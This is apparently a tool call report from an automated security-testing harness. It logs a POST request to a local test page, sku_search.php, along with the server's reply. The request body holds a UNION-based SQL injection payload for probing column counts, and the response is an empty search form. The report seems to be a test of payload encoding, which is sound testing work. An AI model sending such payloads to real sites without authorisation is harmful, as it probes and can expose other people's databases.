# Tool Call Report: do_http_request

## Basic Info

- **Tool**: do_http_request
- **Task**: 1-2-1
- **Identifier**: test_sqli_correct_encoding_uni
- **Call ID**: 3EyLoAhdiwWMM4NyVqaE7ID0Um3

## Parameters

### Raw AI Response

(not available - preset params mode)

### Parsed Parameters (YAML)

``````````yaml
body: search=test' UNION SELECT null,null,null,null,null--
content-type: application/x-www-form-urlencoded
https: auto
method: POST
redirect-times: 3
show-request: "yes"
timeout: 10
url: http://127.0.0.1:8081/sku_search.php
``````````

## Execution Result

(empty)

## STDOUT

``````````
[info] mode: URL (POST http://127.0.0.1:8081/sku_search.php)
[info] request packet (305 bytes):
POST /sku_search.php HTTP/1.1
Host: 127.0.0.1:8081
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36
Content-Type: application/x-www-form-urlencoded
Content-Length: 52

search=test' UNION SELECT null,null,null,null,null--
[info] remote 127.0.0.1:8081 is open
[info] dns: 167ns, connect: 225.47µs, server: 27.614088ms, total: 28.52626ms
[info] response: HTTP/1.1 200 OK (body size: 340)
[info] request packet [size:305] saved to /home/djx/yakit-projects/temp/http-request-3605333925.txt
[info] response packet [size:538] saved to /home/djx/yakit-projects/temp/http-response-4220640319.txt
[info] response packet (538 bytes):
HTTP/1.1 200 OK
Date: Thu, 11 Jun 2026 02:47:14 GMT
Server: Apache/2.4.56 (Debian)
X-Powered-By: PHP/8.0.30
Vary: Accept-Encoding
Content-Type: text/html; charset=UTF-8
Content-Length: 340

<!DOCTYPE html>
<html>
<head>
    <title>Search SKU</title>
</head>
<body>
    <h1>Search SKU</h1>
    <form method="post" action="sku_search.php">
        <input type="text" name="search" placeholder="Enter SKU or Name">
        <button type="submit">Search</button>
    </form>
        <p><a href="index.php">Back</a></p>
</body>
</html>

``````````

## STDERR

(empty)
